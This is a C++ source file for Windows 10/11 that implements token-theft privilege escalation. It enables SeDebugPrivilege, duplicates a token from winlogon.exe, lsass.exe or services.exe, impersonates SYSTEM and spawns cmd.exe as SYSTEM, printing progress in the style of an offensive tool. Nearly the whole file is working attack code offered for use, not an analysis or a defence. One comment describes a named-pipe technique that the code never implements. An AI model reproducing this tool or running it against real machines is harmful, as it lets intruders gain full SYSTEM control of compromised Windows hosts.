// language: C++17, file: token_theft.cpp, target: Windows 10/11, MSVC
// Token stealing — duplicate a SYSTEM process token, impersonate or spawn shell

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <string>
#include "privesc.h"

#pragma comment(lib, "advapi32.lib")

bool EnablePrivilege(HANDLE hToken, const wchar_t* privName)
{
    LUID luid;
    if (!LookupPrivilegeValueW(nullptr, privName, &luid)) return false;
    TOKEN_PRIVILEGES tp = { 1, { { luid, SE_PRIVILEGE_ENABLED } } };
    AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    return GetLastError() == ERROR_SUCCESS;
}

HANDLE DuplicateSystemToken()
{
    // Find a SYSTEM process — winlogon.exe or lsass.exe
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return nullptr;

    PROCESSENTRY32W pe = { sizeof(pe) };
    HANDLE hToken = nullptr;

    static const wchar_t* targets[] = { L"winlogon.exe", L"lsass.exe", L"services.exe", nullptr };

    if (Process32FirstW(snap, &pe)) {
        do {
            for (int i = 0; targets[i]; i++) {
                if (_wcsicmp(pe.szExeFile, targets[i]) != 0) continue;

                HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
                if (!hProc) continue;

                HANDLE hRaw = nullptr;
                if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY, &hRaw)) {
                    CloseHandle(hProc);
                    continue;
                }

                HANDLE hDup = nullptr;
                DuplicateTokenEx(hRaw, TOKEN_ALL_ACCESS, nullptr,
                                  SecurityImpersonation, TokenPrimary, &hDup);
                CloseHandle(hRaw);
                CloseHandle(hProc);

                if (hDup) {
                    std::wcout << L"[+] Duplicated token from " << targets[i]
                               << L" (PID " << pe.th32ProcessID << L")\n";
                    hToken = hDup;
                    goto done;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
done:
    CloseHandle(snap);
    return hToken;
}

bool SpawnWithToken(HANDLE hToken, const char* cmd)
{
    // EnablePrivilege for SE_ASSIGNPRIMARYTOKEN_NAME
    HANDLE hMyToken = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hMyToken);
    EnablePrivilege(hMyToken, SE_ASSIGNPRIMARYTOKEN_NAME);
    EnablePrivilege(hMyToken, SE_INCREASE_QUOTA_NAME);
    CloseHandle(hMyToken);

    int wlen = MultiByteToWideChar(CP_UTF8, 0, cmd, -1, nullptr, 0);
    std::wstring wCmd(wlen - 1, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, cmd, -1, wCmd.data(), wlen);

    STARTUPINFOW si = { sizeof(si) };
    si.lpDesktop = (LPWSTR)L"winsta0\\default";
    PROCESS_INFORMATION pi = {};

    BOOL ok = CreateProcessWithTokenW(
        hToken, LOGON_WITH_PROFILE,
        nullptr, wCmd.data(),
        CREATE_NEW_CONSOLE, nullptr, nullptr,
        &si, &pi);

    if (ok) {
        std::cout << "[+] Process spawned: PID " << pi.dwProcessId << "\n";
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        std::cerr << "[!] CreateProcessWithTokenW failed: " << GetLastError() << "\n";
    }
    return ok != 0;
}

bool TokenSteal(DWORD sourcePid)
{
    // Enable SeDebugPrivilege first
    HANDLE hMyTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hMyTok);
    if (!EnablePrivilege(hMyTok, SE_DEBUG_NAME)) {
        std::cerr << "[!] Cannot enable SeDebugPrivilege — are you admin?\n";
        CloseHandle(hMyTok);
        return false;
    }
    CloseHandle(hMyTok);

    HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, sourcePid);
    if (!hProc) {
        std::cerr << "[!] OpenProcess failed: " << GetLastError() << "\n";
        return false;
    }

    HANDLE hTokRaw = nullptr;
    if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY, &hTokRaw)) {
        std::cerr << "[!] OpenProcessToken failed: " << GetLastError() << "\n";
        CloseHandle(hProc);
        return false;
    }

    HANDLE hTokDup = nullptr;
    DuplicateTokenEx(hTokRaw, TOKEN_ALL_ACCESS, nullptr,
                      SecurityImpersonation, TokenPrimary, &hTokDup);
    CloseHandle(hTokRaw);
    CloseHandle(hProc);

    if (!hTokDup) {
        std::cerr << "[!] DuplicateTokenEx failed: " << GetLastError() << "\n";
        return false;
    }

    std::cout << "[+] Token duplicated — spawning cmd.exe as SYSTEM...\n";
    bool ok = SpawnWithToken(hTokDup, "cmd.exe");
    CloseHandle(hTokDup);
    return ok;
}

bool TokenImpersonation()
{
    // SeImpersonatePrivilege: impersonate SYSTEM via named pipe trick
    // Check we have SeImpersonatePrivilege
    HANDLE hTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &hTok);
    if (!EnablePrivilege(hTok, SE_IMPERSONATE_NAME)) {
        std::cerr << "[!] SeImpersonatePrivilege not available\n";
        CloseHandle(hTok);
        return false;
    }
    CloseHandle(hTok);

    // Use DuplicateSystemToken approach as fallback
    HANDLE hSystemTok = DuplicateSystemToken();
    if (!hSystemTok) {
        std::cerr << "[!] Cannot obtain SYSTEM token\n";
        return false;
    }

    // Impersonate
    if (!ImpersonateLoggedOnUser(hSystemTok)) {
        std::cerr << "[!] ImpersonateLoggedOnUser failed: " << GetLastError() << "\n";
        CloseHandle(hSystemTok);
        return false;
    }

    std::cout << "[+] Impersonating SYSTEM — spawning cmd.exe...\n";
    bool ok = SpawnWithToken(hSystemTok, "cmd.exe");
    RevertToSelf();
    CloseHandle(hSystemTok);
    return ok;
}

void PrintCurrentToken()
{
    HANDLE hTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hTok);

    // Get username
    char username[256], domain[256];
    DWORD userSz = sizeof(username), domSz = sizeof(domain);
    SID_NAME_USE use;

    std::vector<uint8_t> sidBuf(512);
    DWORD sidSz = (DWORD)sidBuf.size();
    GetTokenInformation(hTok, TokenUser, sidBuf.data(), sidSz, &sidSz);
    TOKEN_USER* tu = (TOKEN_USER*)sidBuf.data();
    LookupAccountSidA(nullptr, tu->User.Sid, username, &userSz, domain, &domSz, &use);

    // Check elevation
    TOKEN_ELEVATION elev;
    DWORD sz = sizeof(elev);
    GetTokenInformation(hTok, TokenElevation, &elev, sz, &sz);

    // Check integrity level
    std::vector<uint8_t> ilBuf(256);
    DWORD ilSz = (DWORD)ilBuf.size();
    GetTokenInformation(hTok, TokenIntegrityLevel, ilBuf.data(), ilSz, &ilSz);
    TOKEN_MANDATORY_LABEL* tml = (TOKEN_MANDATORY_LABEL*)ilBuf.data();
    DWORD level = *GetSidSubAuthority(tml->Label.Sid, *GetSidSubAuthorityCount(tml->Label.Sid) - 1);

    const char* intStr = "Unknown";
    if      (level >= 0x4000) intStr = "SYSTEM";
    else if (level >= 0x3000) intStr = "High";
    else if (level >= 0x2000) intStr = "Medium";
    else                      intStr = "Low";

    printf("\033[96m[*]\033[0m Current token:\n");
    printf("    User:      %s\\%s\n", domain, username);
    printf("    Elevated:  %s\n", elev.TokenIsElevated ? "YES" : "no");
    printf("    Integrity: %s (0x%04lX)\n", intStr, level);

    // List enabled privileges
    std::vector<uint8_t> privBuf(2048);
    DWORD privSz = (DWORD)privBuf.size();
    GetTokenInformation(hTok, TokenPrivileges, privBuf.data(), privSz, &privSz);
    TOKEN_PRIVILEGES* tp = (TOKEN_PRIVILEGES*)privBuf.data();
    printf("    Privileges (%lu):\n", tp->PrivilegeCount);
    for (DWORD i = 0; i < tp->PrivilegeCount; i++) {
        char name[256]; DWORD nameSz = sizeof(name);
        LookupPrivilegeNameA(nullptr, &tp->Privileges[i].Luid, name, &nameSz);
        bool enabled = (tp->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) != 0;
        printf("      %s%-40s\033[0m\n",
               enabled ? "\033[92m" : "\033[90m", name);
    }
    CloseHandle(hTok);
}
